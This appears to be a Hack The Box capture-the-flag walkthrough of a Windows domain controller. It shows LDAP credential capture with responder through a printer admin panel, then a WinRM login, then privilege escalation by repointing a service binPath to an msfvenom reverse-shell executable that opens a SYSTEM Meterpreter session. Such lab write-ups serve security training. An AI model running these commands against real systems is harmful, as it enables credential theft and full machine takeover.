**Initial Scan**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-23 15:48 -0700
Nmap scan report for 10.129.95.241
Host is up (0.087s latency).
Not shown: 987 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: HTB Printer Admin Panel
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-06-23 23:07:04Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: return.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: return.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: PRINTER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: 18m36s
| smb2-time: 
|   date: 2026-06-23T23:07:14
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.95 seconds
```

### Web Enumeration
- Navigating to the website, we are able to access the home page. 

![[Pasted image 20260623163908.png]]
- Things to note is that we have some different pages that we can select from. Selecting Fax and Troubleshooting do not give us a page, however Settings does. 

![[Pasted image 20260623164047.png]]
- We can see that within the settings page, we have options that we can tinker with. 
- I mainly want to know what is being sent, so we can set up a listener on our attacking machine an capture some traffic to see what is being sent. 
- Changing the IP to our target machine, the server sends the attacker machine data that can be disclosed. 

![[Pasted image 20260623164644.png]]

### Capturing the LDAP Packet
- Using responder and changing the IP on the website, we are able to capture the data that sent to the LDAP port. 

```bash 
┌──(kali)─(kali㉿kali)-[~]                          
└─$ sudo responder -I tun0                          
[sudo] password for kali:            
                                         __ 
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.                                                 
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|                                                   
                   |__|                             
                                                    
                                                    
[+] Listening for events...

[LDAP] Cleartext Client   : 10.129.95.241
[LDAP] Cleartext Username : return\svc-printer
[LDAP] Cleartext Password : 1edFg43012!!
[+] Exiting...
```
- Responder now gives us a username and password combination

### Machine Access
- Using `evil-winrm` via port 5985, this allows access to the machine directly. 

```
┌──(kali)─(kali㉿kali)-[~]
└─$ evil-winrm -i 10.129.95.241 -u svc-printer -p'1edFg43012!!'                
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\svc-printer\Documents>
```

### User Enumeration / PrivEsc
- Using the current access, we can enumerate the users privileges using `whoami /priv`

```
*Evil-WinRM* PS C:\Users\svc-printer\Documents> whoami /priv                                             
                                                                                                         
PRIVILEGES INFORMATION
----------------------
                                                    
Privilege Name                Description                         State
============================= =================================== =======
SeMachineAccountPrivilege     Add workstations to domain          Enabled
SeLoadDriverPrivilege         Load and unload device drivers      Enabled
SeSystemtimePrivilege         Change the system time              Enabled
SeBackupPrivilege             Back up files and directories       Enabled
SeRestorePrivilege            Restore files and directories       Enabled                                
SeShutdownPrivilege           Shut down the system                Enabled                                
SeChangeNotifyPrivilege       Bypass traverse checking            Enabled                                
SeRemoteShutdownPrivilege     Force shutdown from a remote system Enabled                                
SeIncreaseWorkingSetPrivilege Increase a process working set      Enabled                                
SeTimeZonePrivilege           Change the time zone                Enabled

*Evil-WinRM* PS C:\Users\svc-printer> net user svc-printer
User name                    svc-printer
Full Name                    SVCPrinter
Comment                      Service Account for Printer
User's comment
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            5/26/2021 1:15:13 AM
Password expires             Never
Password changeable          5/27/2021 1:15:13 AM
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script
User profile
Home directory
Last logon                   5/26/2021 1:39:29 AM

Logon hours allowed          All

Local Group Memberships      *Print Operators      *Remote Management Use
                             *Server Operators
Global Group memberships     *Domain Users
The command completed successfully.
```
- The user `svc-printer` has A LOT of privileges, we can also check the group that `svc-printer` is a part of. 

 **Server Operators Group**
 - Since svc-printer is part of the `Server Operators` group, this group allows for svc-printer to edit services and their `binPath`. 

**Enumerating Services**
- We need to understand what services are running on the target box, in order for us to do that we can run the services command to enumerate those services. 

```
*Evil-WinRM* PS C:\Users\svc-printer> services                                                                                                                                                                     
                                                                                                                                                                                                                   
Path                                                                                                                 Privileges Service                                                                            
----                                                                                                                 ---------- -------                                                                            
C:\Windows\ADWS\Microsoft.ActiveDirectory.WebServices.exe                                                                  True ADWS                                                                               
\??\C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{5533AFC7-64B3-4F6E-B453-E35320B35716}\MpKslDrv.sys       True MpKslceeb2796                                                                      
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\SMSvcHost.exe                                                              True NetTcpPortSharing                                                                  
C:\Windows\SysWow64\perfhost.exe                                                                                           True PerfHost                                                                           
"C:\Program Files\Windows Defender Advanced Threat Protection\MsSense.exe"                                                False Sense                                                                              
C:\Windows\servicing\TrustedInstaller.exe                                                                                 False TrustedInstaller                                                                   
"C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"                                                     True VGAuthService                                                                      
"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"                                                                        True VMTools                                                                            
"C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2104.14-0\NisSrv.exe"                                             True WdNisSvc         
"C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2104.14-0\MsMpEng.exe"                                            True WinDefend        
"C:\Program Files\Windows Media Player\wmpnetwk.exe"                                                                      False WMPNetworkSvc
```
- In this case we are going to target `VMTools` service. 
- Using `sc.exe`, we can edit the binPath of the service to point to a malicious executable that was crafted using `msfvenom`. 

```
*Evil-WinRM* PS C:\Users\svc-printer> sc.exe config VMTools binPath="C:\Users\svc-printer\met_rev.exe"   
[SC] ChangeServiceConfig SUCCESS
```
- After successful reconfiguration of the service, we can start up our `multi/handler` on our attacking machine using `metasploit` which will catch the shell that is sent via the executable. 

**Stopping VMTools**
- In order to start the service with the new binPath, we need to stop and start the service again. 

```
*Evil-WinRM* PS C:\Users\svc-printer> sc.exe stop VMTools                                                
                                                                                                                                                                                                                   
SERVICE_NAME: VMTools                                                                                    
        TYPE               : 10  WIN32_OWN_PROCESS                                                       
        STATE              : 1  STOPPED                                                                  
        WIN32_EXIT_CODE    : 0  (0x0)                                                                    
        SERVICE_EXIT_CODE  : 0  (0x0)                                                                    
        CHECKPOINT         : 0x0                                                                                                                                                                                   
        WAIT_HINT          : 0x0
```

```
*Evil-WinRM* PS C:\Users\svc-printer> sc.exe start VMTools                                                                                                                                                         
[SC] StartService FAILED 1053:                                                                                                                                                                                     
                                                                                                                                                                                                                   
The service did not respond to the start or control request in a timely fashion.
```
- Notice that once we start the service back up it shows that there was a failed service. However looking at our meterpreter shell, we can see that it sent a stage and we can now access the machine as `SYSTEM`. 

```
msf exploit(multi/handler) > run                    
[*] Started reverse TCP handler on 10.10.14.21:9001 
[*] Sending stage (199238 bytes) to 10.129.20.38                                                         
[*] Meterpreter session 1 opened (10.10.14.21:9001 -> 10.129.20.38:50640) at 2026-06-23 18:49:11 -0700
                                                    
meterpreter > shell                                 
Process 3948 created.                               
Channel 1 created.                                  
Microsoft Windows [Version 10.0.17763.107]                                                               
(c) 2018 Microsoft Corporation. All rights reserved.
                                                    
C:\Windows\system32>whoami                          
whoami                                              
nt authority\system
```